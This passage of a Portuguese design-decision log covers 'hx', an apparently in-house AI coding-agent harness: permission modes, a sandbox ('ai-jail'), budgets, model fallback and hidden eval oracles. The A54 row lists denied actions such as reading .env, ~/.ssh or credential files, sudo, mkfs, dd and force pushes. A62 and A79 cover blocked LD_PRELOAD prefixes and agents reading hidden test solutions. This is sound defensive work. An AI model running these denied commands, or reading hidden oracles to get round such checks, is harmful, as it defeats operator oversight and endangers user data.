| A35 | Q50: onde mora a permissão — perfil de agente × política de worker × campo `network` da Q38 | **Nos dois, com o mesmo vocabulário `none`/`open`.** Perfil: `network:` no frontmatter (`src/subagents/profiles.ts:20`). Worker: `network = "none"`/`"open"` em string; a lista de hosts da Q38 continua aceita no mesmo campo e implica `none` (`src/workers/config.ts:87`) — compatível com toda política existente. Teto no vanilla: só `researcher` chega a `open` (`config.ts:102`); nunca delegável por grant. Toda escolha de ferramentas de um perfil passa por `profileTools` (`profiles.ts:32`), que tira `web_*` de perfil sem `open` mesmo quando ele não lista ferramentas (antes, perfil sem lista recebia o registry inteiro) | `test/subagents/profiles.test.ts`, `test/workers/config.test.ts` "NET.2/NET.3" |
| A36 | Q50: busca sem chave — DuckDuckGo HTML × API paga | **DuckDuckGo HTML** (`https://html.duckduckgo.com/html/?q=`), escolha do operador: sem chave nem custo; o parser lê `result__a`/`result__snippet` e descarta anúncios (`y.js`). Risco aceito: o motor pode limitar ou mudar o HTML; o `web_search` então devolve `ERROR: … no results` em vez de inventar | `src/tools/web.ts:304`; sonda real de 2026-10-05 (10 resultados para "bun runtime") |
| A37 | Q51: classe de falha de `halted_idle` — `env` ou `agent` | **`env`.** Toda decisão do agente emite evento (`llm_call`, `tool_call`, `delegate`…); uma hora sem nenhum evento quer dizer que nada no run se moveu: comando, `claude -p`, worker ou provedor travado além do próprio timeout. Não é escolha do modelo (`agent`) nem estouro de gasto (`budget`, que fica com `time_limit`). Coerente com `halted_resources` (Q48): causa do ambiente, retomável | `failureClassOf` em `src/workflows/types.ts`; `finishAgentic` em `src/orchestrator/machine.ts`; `test/orchestrator/idle.test.ts` "IDLE.2" |
| A38 | Q51 × Q20.3: com `max_wall_seconds` ligado por padrão, o filho de `delegate`/`spawn_team` herdava **30%** do tempo de parede (`childBudget`) — 54 min de 3 h | **O tempo de parede não é mais fatiado:** o filho recebe o teto do run e o prazo restante do pai (Q20.3 segue valendo). Com a fatia, um filho que trabalha seria parado aos 54 min, contra a regra do operador ("se está trabalhando, continua"); o filho parado é coberto pelo watchdog ocioso, que é do run e vê os eventos do filho. Custo, tokens e chamadas continuam fatiados | `childBudget`/`childBudgetFrom` em `src/kernel/budget.ts`; `test/kernel/budget.test.ts` "IDLE (A38)" |
| A39 | Q51: onde moram os padrões 3 h / 1 h | **No loader (`DEFAULT_TIME_LIMITS` em `src/config/index.ts`), para `[budget]` e `[budget_agentic]`;** o `defaultBudget()` do núcleo continua com tudo desligado (0), para quem monta um `Budget` à mão (testes, `hx mcp` por injeção) não herdar um relógio. O watchdog é do **run** (`run`/`resume`/`runWorkflow`/`runAgentic`), não do agente; fica **fora** da sessão interativa (`openSession`, a espera pelo operador é ociosa por natureza) e do caminho legado (`runLegacy`) | `src/config/index.ts`; `armIdle` em `src/orchestrator/machine.ts` |
| A40 | Q52: de onde sai o orçamento dos filhos no `--agentic` e qual é a fatia justa | **De `[budget_agentic]`, com a regra de fatia de sempre.** Antes só o gerente usava `[budget_agentic]`; `delegate`/`spawn_team` tiravam a fatia do `[budget]` normal (`max_llm_calls = 80` no observatório: filhos parados em "gasto=70 teto=70" e "gasto=80 teto=80", run `20261005T170638-8b305b`). Agora o `runAgentic` troca o `Orchestrator.budget` por `[budget_agentic]` e refaz o registry: gerente, filhos e `<run_context>` deles leem o mesmo teto. A fatia continua a de `childBudgetFrom`: 30% do teto (`delegate`) ou 30%/n (`spawn_team`, com n = atribuições da chamada; até 2026-10-08 o código dividia pelo número de perfis delegáveis, o que com 16 perfis dava ~2% a cada trabalhador; `test/tools/team.test.ts` "BUDGET") somados ao gasto do run e limitados ao teto — "o que resta" entra como limite, não como base; teto 0 segue ilimitado no filho. **Descartado:** 30% do que resta (encolhe em progressão geométrica e mata a re-delegação, que o run real fez 4 vezes). A sessão interativa (`openSession`) não muda: risco residual | `runAgentic` em `src/orchestrator/machine.ts`; `test/orchestrator/agentic-honesto.test.ts` "AG.1" |
| A41 | Q52: identidade do git no `commit` dentro do jail | **Resolvida no host e passada no ambiente do comando.** No modo do orquestrador o ai-jail não herda o ambiente (`--inherit-env` vem desligado) nem vê o `~/.gitconfig`; medido: `git commit` no jail sai com "unable to auto-detect email address (got '…@ai-sandbox.(none)')". Ordem: `git -C <raiz> config user.name/user.email` no host (local + global) → `[git] user_name/user_email` do config → `hx <hx@localhost>`. Vai como prefixo `GIT_AUTHOR_*`/`GIT_COMMITTER_*` do `git commit` (não como `--env` do ai-jail): vale igual em jail, local, ssh e container. O `commit` é a única escrita de git do harness no jail (o diff do revisor usa índice temporário com `git add -N`, sem commit; o snapshot roda no host) | `resolveGitIdentity`/`gitIdentityEnv` em `src/tools/agentic.ts`; `test/tools/agentic.test.ts` e `test/operations/jail-git.test.ts` "AG.2" |
| A42 | Q52: desfecho do `--agentic` quando o commit falhou ou o trabalho delegado falhou | **`halted_commit_failed` e `halted_delegation_failed`, nunca `completed`.** Decide a **última** tentativa de `commit`: falha do git (`commit_failed`) → classe `env`; recusa dos portões (`commit_attempt passed=false`) → `agent`; um commit posterior bem-sucedido limpa. Uma delegação com `ok=false` (`delegate_done`/`child_done`) fica pendente até uma delegação posterior **ao mesmo agente** dar certo; o commit não a cobre (no run real o gerente commitou só a lógica pura depois de duas falhas). Classe `budget` se alguma pendente parou por `budget_exceeded`/`time_limit`, senão `agent`. O que faltou vai em `incomplete` no `report.json` e no `agentic_run_end`; o resultado das ferramentas avisa o gerente, e o perfil `manager` abre a mensagem final com o fato. **Descartado `completed_partial`:** o prefixo `completed` fecha o handoff do ai-memory (A27) e a TUI o pinta de verde. Run sem nenhuma tentativa de commit segue com o desfecho do gerente (risco residual) | `AgenticLedger` em `src/orchestrator/agentic-outcome.ts`; `test/orchestrator/agentic-honesto.test.ts` "AG.3" |
| A43 | Q52 × Q08: `failureClass` do `--agentic` | **Sempre que `outcome ≠ completed`.** O `finishAgentic` só preenchia a classe em `halted_resources`/`halted_idle`; agora usa `failureClassOf` como as outras saídas (classe explícita do A42 quando há) | `finishAgentic` em `src/orchestrator/machine.ts` |
| A44 | Q53: como o filtro do `run_command` trata a barra invertida | **Como o bash.** Fora de aspas a barra torna literal o próximo caractere (inclusive `\|`, `;`, `>`, `&` e espaço); entre aspas duplas só `\"`, `\\`, `\$` e `` \` `` escapam e a barra some — antes de qualquer outro caractere ela fica; entre aspas simples nada escapa. Barra no fim do comando (continuação de linha) é recusada. Critério: **o filtro vê o mesmo argv que o bash executa** (o teste compara com o `bash` real). Antes, `\"` fechava as aspas e o `\|` de uma regex virava pipe: 8 `grep` de leitura recusados no run `20261005T201818-f5c59e` | `parseCommand` em `src/tools/shell.ts`; `test/tools/shell-quotes.test.ts` |
| A45 | Q54: semântica dos campos novos do `llm_call` | **`model` segue sendo o servido; `requestedModel` sempre presente; `durationMs` é o tempo de parede de `complete()`.** Ou seja: do envio da 1ª tentativa ao fim do corpo, incluindo retries, fallback e o streaming inteiro, que é o que o agente esperou. A latência só do modelo servido fica para quando houver uso (o `model_fallback` já marca a troca). `cachedTokens`/`cacheCreationTokens` só aparecem quando > 0 (provedor que não reporta ≠ zero). No Langfuse os campos novos vão no `metadata`, não no `usageDetails`: o `inTokens` do hx já inclui o cache (convenção OpenAI) e a soma do Langfuse contaria duas vezes. O sink `onEvent` do cliente não estava ligado em produção, então `llm_retry`/`cost_unknown` nunca chegaram a um `events.jsonl`; agora estão ligados | `complete` em `src/kernel/llm.ts`; `llm_call` em `src/kernel/loop.ts`; `payloadMeta` em `src/observability/langfuse.ts` |
| A46 | Q54: o 400 `model_not_found` repetido antes de cada 200 e os trios de 401 | **É o hx (e a falha de refresh do proxy): memória de 15 min por cliente.** Com o modelo fora do catálogo, cada `complete()` pedia o modelo primário, levava o 400 e caía no fallback; agora o modelo indisponível fica fora da cadeia por 15 min (o proxy recarrega o catálogo a cada 3 h e num restart; 15 min não prende o run num fallback depois que o modelo volta). O salto não gera evento: o `llm_call` mostra `requestedModel ≠ model`. 429 não é memorizado (cooldown é por credencial e curto). **Descartado:** tirar o modelo da cadeia até o fim do run (um run de 3 h não veria o modelo voltar). **Os 401 são a suíte de testes; nenhum caminho de produção manda requisição sem chave.** `test/cli.test.ts` passou a usar um proxy falso (`Bun.serve`) que responde 401 e conta os hits, e o `projeto()` grava o `base_url` dele. Os testes que querem "proxy fora" seguem em `127.0.0.1:9`. **Descartado:** bloquear o proxy real no preload, porque o preload não alcança os `hx` subprocessos | `#skipUnavailable` em `src/kernel/llm.ts`; `test/cli.test.ts` |
| A47 | Q54: alias de ferramenta do CLIProxy (OAuth do Claude) | **O 500 `restore Claude OAuth tool name` repete como 502/503/504, e o nome vazado recebe uma dica, sem mapeamento.** É falha do proxy, não do pedido, e outra amostra do modelo costuma passar; esgotadas as tentativas, vai para a cadeia. Quando o alias vaza (`meadow_read_file`, `mcp__economy_require`), o `ERROR: unknown tool` diz o nome real (`read_file`, se o nome termina em `_<ferramenta>`) e o modelo chama de novo. **Descartado:** executar pelo alias (seria adivinhar uma ferramenta, inclusive mutante, a partir de um nome inventado pelo proxy). O proxy não é alterado. **2026-10-12: alias com candidato único é executado (decisão do operador).** Nos 26 runs do finance-plan, 14 chamadas recusadas assim custaram uma iteração cada, todas com um só candidato. Candidato = ferramenta registrada `t` com o nome igual a `<palavra>_t`, palavra em `^[a-z]+$`; o loop resolve o alias antes da repetição, do `complete_task`, dos hooks e da permissão (que veem o nome real), emite `tool_alias_resolved {agent, alias, tool}`, o `tool_call` registra o nome real e o resultado leva a linha ``(called as `<alias>`; ran `<tool>`)``. Sem candidato único, segue a recusa com a dica | `proxyAliasFailure` em `src/kernel/llm.ts`; `resolveAlias`/`aliasCandidates`/`#aliasHint` em `src/tools/registry.ts`; `runToolCalls` em `src/kernel/loop.ts` |
| A48 | Q54 × A42: delegação cujo filho lança | **Conta como delegação que falhou.** `delegate` emite `delegate_done ok=false` com `reason` `llm_error` (LLMError) ou `exception` e relança: a ferramenta continua respondendo `ERROR: running 'delegate' failed` ao gerente. Em `spawn_team`, o filho que lança vira resultado `ok=false` com `ERROR: …` e `child_done`, e os irmãos seguem. Antes, o `Promise.all` rejeitava sem `child_done` e o trabalho dos irmãos se perdia. O `AgenticLedger` não muda: lê os mesmos eventos | `thrownReason` em `src/tools/subagent.ts`; `runOne` em `src/tools/team.ts` |
| A49 | Q54: modelo de perfil vanilla sem cadeia num projeto com `[fallback_models]` próprio | **Cadeias padrão no código, sob as do usuário e do projeto, e aviso no `hx doctor`.** O perfil vanilla (`reviewer` = `gpt-5.6-terra`, `manager` = `claude-opus-5-5`, `reader`/`researcher` = `gpt-oss-120b-medium`) chega a todo projeto pelo piso do ADR-0018, mas a cadeia dele só existia no `config.toml` do repo do hx. O 429 de cota (`usage_limit_reached`) já era fallbackable desde o Q07 (testado com a config real): faltava a cadeia, não a regra. As do projeto vencem modelo a modelo, e `modelo = []` desliga uma cadeia padrão. O doctor lista modelo de papel/perfil sem nenhuma alternativa. **Risco:** a tabela padrão envelhece com os perfis; ela fica ao lado dos perfis vanilla quando um deles trocar de modelo | `DEFAULT_FALLBACK_MODELS`/`modelsWithoutFallback` em `src/config/index.ts`; `hx doctor` em `src/cli.ts` |
| A50 | Q55 × §2 (não objetivo "classificador LLM como única barreira de aprovação"): quem decide no modo `auto` | **Substitui o não objetivo para o `auto`, por decisão do operador (2026-10-05: "os agentes mais inteligentes deveriam ter a liberdade de rodar os comandos necessários ou autorizar os comandos necessários").** A barreira é o ai-jail (sem rede, escrita confinada) **mais um piso determinístico** que ninguém autoriza; dentro deles, o agente decide. Não há classificador LLM: piso e classes são código. **Descartado:** o primeiro desenho desta trilha (pausar e esperar `hx approve` do operador por arquivo, com timeout) — o operador não quer aprovar nada | [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md); `src/permissions/policy.ts` |
| A51 | Q55: `auto` fora do jail | **Funciona, com aviso.** Em `local`/`ssh`/`container` a barreira é só o piso: o report grava `auto_without_jail` e o `hx doctor` avisa. **Descartado:** exigir jail (o operador roda em VM e por ssh) | `Orchestrator` em `src/orchestrator/machine.ts`; `test/orchestrator/permissions-auto.test.ts` "Q55.3" |
| A52 | Q55: como o filho obtém permissão para o destrutivo no `--agentic` | **Ferramenta `authorize(agent, pattern, reason)` do gerente**, determinística e auditável: o filho recebe `BLOCKED: needs authorization from the manager: <motivo>` e relata; o gerente autoriza e delega de novo; a autorização vale até o fim do run para aquele perfil (ou `*`). `pattern` = tokens exatos de cada parte destrutiva (`*` final libera o resto) ou `path:<glob>` para caminho protegido; padrão que cai no piso é recusado. **Descartado:** chamada síncrona ao modelo do gerente para julgar (não determinística, cara, injetável pelo pedido); prefixo de tokens como a allowlist (`rm -rf build` cobriria `rm -rf build src`) | `AutoPolicy.authorize`/`authorizeTool` em `src/permissions/auto.ts`; `test/permissions/policy.test.ts`; `test/orchestrator/permissions-auto.test.ts` "Q55.5" |
| A53 | Q55: quem tem autoridade | **Campo `authority: true` no frontmatter do perfil; hoje só o `manager`.** Roda o destrutivo direto e, só no `auto`, recebe `authorize` injetada pelo orquestrador (`toolsOf`), fora do `tools:` porque só existe nesse modo. O piso vale também para ele | `AgentProfile.authority` em `src/subagents/profiles.ts`; `.ai/agents/manager.md` |
| A54 | Q55: o piso e as classes | **Piso:** escrita/remoção fora da raiz (comando não só-leitura com caminho de fora; `write_file`/`edit_file` fora), `.env*`/`*credentials*`/`~/.ssh`/config do CLIProxy (leitura ou escrita, qualquer ferramenta), `sudo`/`doas`/`su`/`runuser`/`pkexec`, disco/sistema (`mkfs*`, `dd of=`, `fdisk`, `parted`, `wipefs`, `shutdown`, `reboot`, `poweroff`, `halt`, `systemctl reboot\|poweroff\|halt`), `git push --force`/`-f`/`+refspec` ou para `main`/`master`; através de wrappers e `bash -c`; comando ilegível varrido pedaço a pedaço. **Destrutivo:** Q32 + `git push`, `git reset --hard`, `git clean` (exceto `-n`), `git checkout`/`restore` em massa (`.`, `:/`, diretório, glob ou mais de 3 caminhos; `checkout -f`), `chmod/chown/chgrp -R`, escrita protegida, comando ilegível e `ask` de hook. O hook do strict não ganha as famílias novas (o strict não muda) | `floorReason`/`classifyCall` em `src/permissions/policy.ts`; `test/permissions/policy.test.ts` |
| A55 | Q55: sem gerente — workflow e workers | **O destrutivo de agente sem autoridade fica BLOCKED** com a explicação (não há quem autorize); o benigno roda. Workers (ADR-0016) usam a mesma política sem gerente, com a capacidade de caminhos do jail deles intacta; a marca `permitted` no `ToolContext` (só o loop põe) é o que dispensa a allowlist no `run_command` | `runnerFor(…, { worker: true })` e `AutoPolicy.withAllowlist`; `test/orchestrator/permissions-auto.test.ts` "Q55.3/Q55.5" |
| A56 | Q55: auditoria e texto para o modelo | **Eventos `auto_command` (todo comando fora da allowlist que roda, com `classification` e `authorizedBy` = `auto`/`authority`/`manager:g<n>`), `auto_blocked` (toda recusa, com `floor`) e `authorization_granted`; autorizações também em `.ai/runs/<runId>/authorizations.jsonl` e em `hx authorizations [--run] [--json]` (só leitura).** No `<run_context>`, só no `auto`, a linha `permissions: auto — …` por papel (autoridade, filho com gerente, sem gerente); no `strict`, o BLOCKED da allowlist diz como o operador libera em vez de "Ask the human to authorize it." Portão de hook segue síncrono (nada espera humano); `checkToolCall` ganha `collectAsk` para que um `ask` não esconda uma negação dura posterior. Q51 intocado | `src/permissions/auto.ts`, `src/cli-commands/authorizations.ts`, `src/prompts/run-context.ts`, `STRICT_HINT` em `src/tools/shell.ts`, `src/hooks/registry.ts` |
| A57 | Q56 × SPEC-0011 F37: onde fica o jail do MCP | **Fora do servidor; dentro de cada run.** O servidor só lança e lê runs; quem executa ferramentas é o run, pelo backend do projeto (`jail` por padrão, falha fechado — Q31). Com o servidor no jail, o run destacado herdava um jail sem rede/chave e aninhado ao próprio, o registro do projeto caía (`CONNECTION_CLOSED`) e o `ai-jail` regravava o `.ai-jail` do repo. A F37 fica substituída por esta | `.mcp.json`; `test/cli.test.ts` "Q56.7"; ADR-0025 |
| A58 | Q56: quem escolhe o runId | **Quem lança.** `hx_start` gera o id (mesmo formato do Orchestrator) e passa `--run-id`; assim devolve o id na hora, sem esperar nem adivinhar pela pasta mais nova (corrida com runs em paralelo). `assertRunId` valida antes de qualquer efeito | `Orchestrator` (`opts.runId`), `src/cli.ts` (`--run-id`); `test/orchestrator/run-id.test.ts`, `test/cli.test.ts` "Q56.1" |
| A59 | Q56: como o run fica destacado e onde moram pid e log | **`setsid` + `unref`, stdio em arquivo, tudo dentro da pasta do run.** `process.json` (pid, início, modo) e `process.log` ficam em `.ai/runs/<id>/` — nada novo fora da pasta de runs do projeto (que o git dos projetos já ignora). O `hx_start` espera até 3 s pelo primeiro evento; se o processo sai antes (admissão Q48 recusada, config inválida), devolve o motivo com o fim do log e apaga a pasta, sem run fantasma. Interromper confere em `/proc/<pid>/cmdline` que o pid ainda é do run | `src/mcp/control.ts`; `test/mcp/control.test.ts` |
| A60 | Q56: os `hx__<workflow>` síncronos | **Ficam, com aviso.** A descrição ganha "Synchronous: blocks until the workflow ends. Prefer hx_start for long work." Removê-los quebraria quem já os usa; o caminho novo cobre o mesmo uso sem prender a sessão | `src/mcp/server.ts`; `test/mcp/server.test.ts` |
| A61 | Q57 × Q01 (D2): IMPLEMENT que para no limite depois de escrever | **Os portões decidem sobre o que existe.** Só `max_iterations` e `exploration_limit` da fase IMPLEMENT, e só quando o diff do working tree (com arquivos novos, sem a pasta de runs do hx) mudou em relação ao de antes da fase: emite `implement_limit_salvaged {reason}` e segue a VALIDATE (verde → REVIEW, vermelho → CORRECT de costume). Sem diff novo ou com o git falhando, `halted_no_progress` como em Q01. `repetition_limit`/`truncated` e o CORRECT ficam fora: loop repetido não é progresso, e o CORRECT já tem o orçamento de correções. O `runLegacy` não muda | `src/workflows/implement.ts` (`SALVAGEABLE`); `test/workflows/runner.test.ts` "Q57.1"; `test/orchestrator/e2e-fake-llm.test.ts` "Q57.1" |
| A62 | Q57 × Q04: atribuição de ambiente antes do comando no strict | **Lista fechada, valor simples.** `FORCE_COLOR`, `NO_COLOR`, `CI` e `TERM` com valor `[A-Za-z0-9_.-]{0,32}` podem prefixar uma parte; o prefixo da allowlist casa nos tokens depois delas. Qualquer outra variável (`PATH=`, `LD_PRELOAD=`, `NODE_OPTIONS=`…) muda o que roda e segue bloqueada; atribuição sozinha é parte vazia. São variáveis só de saída/terminal: não abrem programa novo | `ENV_PREFIX` em `src/tools/shell.ts`; `test/tools/shell.test.ts` "Q57.2" |
| A63 | Q57: arquivos de rascunho que chegam ao commit | **O revisor decide; o código só avisa.** O revisor recebe a seção `New untracked files` e o perfil manda recusar arquivo novo que a tarefa não pede; o VALIDATE emite `stray_file_suspect {path}` (uma vez por arquivo) para nome de rascunho (`scratch*`, `tmp*`, `temp*`, `debug*` seguidos de `.`/`_`/`-` ou fim, pasta `tmp/`/`temp/`, `*.log`, `*.tmp`). O aviso não reprova: nome é heurística, e um `debug.ts` pode ser o pedido | `newFilesBlock`/`isStrayFile` em `src/prompts/review.ts`, `untrackedFiles` em `src/orchestrator/handoff.ts`; `test/prompts/review.test.ts` e `test/workflows/runner.test.ts` "Q57.3" |
| A64 | Q57 × emenda ADR-0007: quando avisar a exploração | **`exploration_nudge_after` 12 → 8; `exploration_stop_after` fica 20.** Com 12, o aviso chegava com 8 leituras de folga e o modelo já tinha decidido explorar; com 8, sobram 12 leituras para mudar de rumo. O perfil pede a primeira edição depois de ler só o que a tarefa aponta. O limite duro não muda: o salvamento de A61 cobre quem para nele depois de escrever | `DEFAULT_COMPACTION` em `src/kernel/compaction.ts`; `test/kernel/loop.test.ts`, `test/config.test.ts` |
| A67 | Q58: 400 `stream_options can only be set if stream is true` | **Repete o mesmo modelo sem streaming, uma vez, e lembra para as próximas chamadas; se ainda falhar, vai para a cadeia de fallback.** O hx só manda `stream_options` junto com `stream: true` (pedido válido); quem erra é o caminho do provedor no proxy, que converte o pedido em não-streaming e esquece o campo (visto com `gpt-oss-120b-medium`, run `20261006T003651-79e48c`: a delegação ao researcher morreu com 400 sem cair no Haiku). O modelo funciona — só o streaming não —, então trocar de modelo de cara desperdiçaria o preferido; e um 400 genérico continua fatal (A46). Quem pediu stream recebe a resposta inteira num pedaço só; evento `llm_stream_disabled` | `streamUnsupported` e `#noStream` em `src/kernel/llm.ts`; `test/kernel/llm.test.ts` (dois casos) |
| A70 | Q59: `hx eval` com o agente real depois da Q48 | **`env` explícito no `Bun.spawn` do `hx run`.** O `hx eval` é governado (Q48): toma a trava da máquina e grava `HX_RUN_TOKEN` no `process.env`; o `Bun.spawn` sem `env` não repassa mutação do `process.env` (medido no Bun 1.4.2: `process.env.X = "y"` e um `sh -c 'echo $X'` filho imprime vazio). Cada `hx run` filho tentava a trava, era recusado em 0,1 s ("já há um run pesado nesta máquina … hx eval") e a tentativa saía `error/env` com 0 tokens: desde a Q48 o eval com agente real não rodava. Dentro do `bun test` a mutação passa, o que escondia o defeito; o teste roda num processo à parte. A tentativa sem resumo agora guarda o fim do stderr (`hx-stderr.txt`) | `src/eval/agent.ts` (`hxAgent`); `test/eval/runner.test.ts` "Q59/A70" |
| A71 | Q59: a sala 08 que violou M2 (§8.1) | **Nada na smoke; M2 medido por tentativa.** Decisão do operador de 2026-10-05: o os-study-planner não testa mais o hx; a suíte smoke (01–08) e os baselines `f05ae73`/`df34c2d` ficam congelados como histórico, sem rodar nem corrigir. Cada tentativa grava `reviewApproved` (o `approved` do último evento `review`; `null` sem revisão) e `falseApproval` (revisor APPROVED e oráculo reprovado); o resumo conta `falseApprovals` por caso e no total e o `hx eval` imprime `⚠ M2`. Antes de descartar a sala, o run, o diff contra a base e a saída do oráculo vão para `evals/results/<ts>/<runId>/`, para ler o que o revisor viu | `src/eval/{agent,runner,summary}.ts`; `test/eval/runner.test.ts` "Q59/M2", "Q59: a tentativa deixa o run"; `test/eval/summary.test.ts` "Q59/M2" |
| A72 | Q59: como um caso real é empacotado | **Árvore inicial copiada, não referência a um checkout.** `evals/observatorio/<caso>/repo/` é a árvore do pai do commit da tarefa (sem `tui/`, sem `config.toml` do hx, sem pesquisa, só a tarefa do caso em docs/tarefas); a sala vira um repo novo com essa árvore no commit raiz (`git add -f`: as fixtures reais ficam sob .ai/runs), a sobreposição da suíte no segundo commit e `bun install --frozen-lockfile` do `bun.lock` do caso. `reference/` (os arquivos do commit da tarefa) fica ao lado do oráculo, com a mesma exposição dos testes ocultos: a sala só recebe `repo/` e o jail não monta `evals/`. `origin` registra os dois commits. `bun test` do hx passa a varrer só `test/` (`bunfig.toml`), porque os repos empacotados têm os próprios `*.test.ts` | `src/eval/{suite,workspace}.ts`; `evals/.gitignore`; `test/eval/observatorio.test.ts` "sala empacotada" |
| A73 | Q59: oráculo justo (a lição do M2) | **Testes ocultos só pelo contrato da tarefa.** Os testes do commit da tarefa foram reescritos para o que a tarefa fixa: nada de nome interno que ela não dá (`readTimeline`, `startServer`, `readEventPayload`, `FileReader`) e nada que ela não pede (`ts` ISO no evento do payload, `warnings` do `loadConfig` malformado, o formato `ok=` do detalhe). O critério 4 da F3d-3 (índice por offset) só se vê por dentro e fica com os testes do agente. Editar teste existente é permitido (a referência da F3d-3 ajusta tipos em `server.test.ts`/`web.test.ts`); sumir ou desligar, não. `--check-oracles` prova falha no início **e** passe na referência | `evals/observatorio/*/oracle/`, `evals/observatorio/lib.sh` (`tests_not_weakened` por nome); `test/eval/observatorio.test.ts` "oráculos" |
| A74 | Q59: quais tarefas do observatório viram caso | **F1b, F2 e a parte de API da F3d-3.** Ficam fora: F1 (as fixtures eram inventadas; as reais chegaram na F1b), F5d (o contrato só existe por interfaces injetáveis sem nome fixado; o oráculo teria de adivinhar a forma) e a TUI em Go da F3d-3 (outro runtime, portões `tui:*`). A fixture de payload da F3d-3 é a conversa real de um run do hx no observatório: entra como fixture de teste (varrida por padrões de segredo, nada achado); nenhuma pasta .ai/runs dos runs que entregaram as tarefas vai junto. Tarefas copiadas como estavam, salvo a F3d-3, recortada para a API e o item 4 | `evals/observatorio/*/task.md`, `origin` |
| A75 | Q60: 429 `usage_limit_reached` repetido a cada chamada | **Cota esgotada entra na memória de 15 min da A46; o 429 comum continua sem memória.** A A46 deixou o 429 de fora porque o cooldown do proxy é por credencial e dura segundos; a cota da conta (Codex `usage_limit_reached`, OpenAI `insufficient_quota`) volta em horas. Com a conta do Codex sem cota (2026-10-05), o revisor pedia `gpt-5.6-terra`, levava o 429 e caía no `claude-sonnet-5` em toda chamada. A detecção é pelo texto do erro (como o `model_not_found`); 15 min, e não o `resets_in_seconds` do provedor, porque re-autenticar a conta no proxy devolve a cota antes do prazo. **Descartado:** memorizar todo 429 (prenderia o run no fallback por um cooldown de segundos) | `quotaExhausted` em `src/kernel/llm.ts`; `test/kernel/llm-medicao.test.ts` "Q60" (dois casos) |
| A76 | Q61: quais tarefas entram na suíte ampliada | **F4, F6 e F5c, só a API.** Cada uma fixa rotas e campos na própria tarefa, então o oráculo testa pela rota HTTP (A73). F4 vai do commit de feature `0eb8d36` e do pai `b538c18`, não do merge: o pai do merge (`1bcf21d`) renomeou a VM `planner` → `vitrine` sem atualizar dois testes do próprio observatório, e a árvore inicial nasceria vermelha. Na F6 os dois testes vêm da referência pelo mesmo motivo. Os alertas da F6 dependem do relógio: o oráculo gera os runs no teste com horário relativo ao agora, sem relógio injetável (nome que a tarefa não fixa). Na F5c um proxy falso (`Bun.serve`) faz o papel do CLIProxy; o parser do journal e as janelas ficam fora (sem contrato público). **Descartado:** F5a (o coletor só se vê por `ssh` injetável), F5d (A74) e as telas em Go | `evals/observatorio/0{4,5,6}-*/`; `test/eval/observatorio.test.ts` |
| A77 | Q61: o portão `gate_tests` não via teste vermelho | **Exit do `bun test` capturado direto.** `${PIPESTATUS[0]}` depois de `out="$(bun test … | _strip)"` vale sempre 0 (o pipe roda no subshell da substituição); o portão só reprovava pela contagem mínima de verdes. Achado ao empacotar o caso 04: dois testes vermelhos da árvore passavam. O baseline `50b2f1b` foi medido com o portão cego; o novo baseline o substitui | `evals/observatorio/lib.sh`; `test/eval/observatorio.test.ts` "Q61: teste vermelho…" |
| A78 | Q61: revisor que gasta as iterações lendo | **Último turno sem ferramentas pedindo o veredito (`final_verdict: true` no perfil).** No caso 03 do baseline o revisor usou as 12 iterações e saiu sem veredito (`completed_unreviewed`). Uma chamada a mais, sem ferramentas; a resposta passa pelo `parseVerdict` como qualquer revisão, e sem APPROVED/REJECTED na 1ª linha continua inconclusiva. **Descartado:** subir `max_iterations` (o revisor gastaria mais lendo e o limite só andaria) | `finalVerdictTurn` em `src/kernel/loop.ts`; `finalVerdict` em `src/subagents/profiles.ts`; `.ai/agents/reviewer.md`; `test/kernel/loop.test.ts` "Q61" |
| A79 | Q61: solução escondida legível sem jail | **`hx eval` recusa caso com `reference/` numa sala com backend efetivo `local`.** `reference/` e `oracle/` ficam em `evals/`, fora da sala, e só o jail (que não monta `evals/`) impede a leitura por caminho absoluto. O jail já falha fechado sem o ai-jail (Q31), então o furo era só a config declarar `local` | `assertHiddenSafe` em `src/eval/runner.ts`; `test/eval/oracle-failures.test.ts` "Q61" |
| A80 | Q62: as pendências condicionadas com dado real | **Medir antes de implementar; nenhum gatilho disparou.** Amostra: 28 runs reais com `events.jsonl` (25 do observatório, `20261004T230224-cde265`…`20261006T011407-757945`, e 3 do estante-livros) e 42 tentativas dos três baselines de `evals/baselines/` (`python3 evals/tools/gatilhos-q62/medir.py` e `falhas.py`). Fechados com dado: Q26 (cascata), Q29, Q33, Q46, L4, L8, L13. Seguem condicionados com a evidência atualizada: Q36 (G1 0 de 2), Q41 (nenhum run com wiki ativa), Q35/L14 (máx. 112k tokens por chamada). **Descartado:** implementar os itens P2 por garantia — cada um tem risco próprio (edição no lugar errado, modelo que não lê o spill, hooks com estado) e o ganho medido fica abaixo de 1–3% | §11; marcadores **Fechado com dado (Q62)** e **Revisto (Q62)** nos itens |
| A81 | Q35 antes do gatilho L14 | **Já estava implementado** (`abe586a`, auditado em R6); a decisão do operador de 2026-10-07 fechou só os testes de guarda (Q35.1 na compactação completa; Q42.4: compactação não altera messages[0..1]). O `history-<n>.jsonl` traz o transcript redigido quando o payload está ligado (padrão) e só metadados com `HX_LOG_PAYLOADS=0` | `955d108`; `test/kernel/compaction.test.ts`, `test/kernel/compaction-wiki.test.ts` |
| A82 | Q36 antes do gatilho G1 (0 de 2 na Q62) | **Implementar por decisão do operador, opt-in.** `hx run --plan` (ou `plan: true` no workflow `implement`, também pelo MCP) roda a fase PLAN com o perfil `planner` (`[models] planner` → `model:` do perfil, `claude-opus-5-5`); escrita confinada a `.ai/runs/<id>/plan.md` (`src/tools/confine.ts`, o resto devolve `BLOCKED:`), plano no bloco `<plan>` do IMPLEMENT e do CORRECT; sem `plan`, fases e eventos idênticos. **Descartado:** chave de config ligando o PLAN para todo run (superfície maior sem dado de ganho) | `6e17240`; `test/workflows/runner.test.ts` "Q36.1–2"/"Q36 C3", `test/tools/confine.test.ts`, `test/orchestrator/plan-phase.test.ts` |
| A83 | Q41 antes do gatilho G3 | **Implementar por decisão do operador; a medição vem depois.** Ordem estável → volátil sem custo de comportamento (o conteúdo dos blocos não muda); se Q41.2 não mostrar os +5 p.p., a ordem fica e o item fecha sem ganho comprovado | `018a960`; `test/wiki/briefing.test.ts`, `test/orchestrator/wiki-integration.test.ts` "Q41.1" |
| A84 | Q46 antes do gatilho G5 | **Implementar por decisão do operador; nunca automático.** O operador exporta e ingere, o curador destila à mão; texto importado contido por cerca, `trust: untrusted`, redação e revisão | `9137c41`; `test/wiki/command.test.ts` "Q46.1", "C2" |
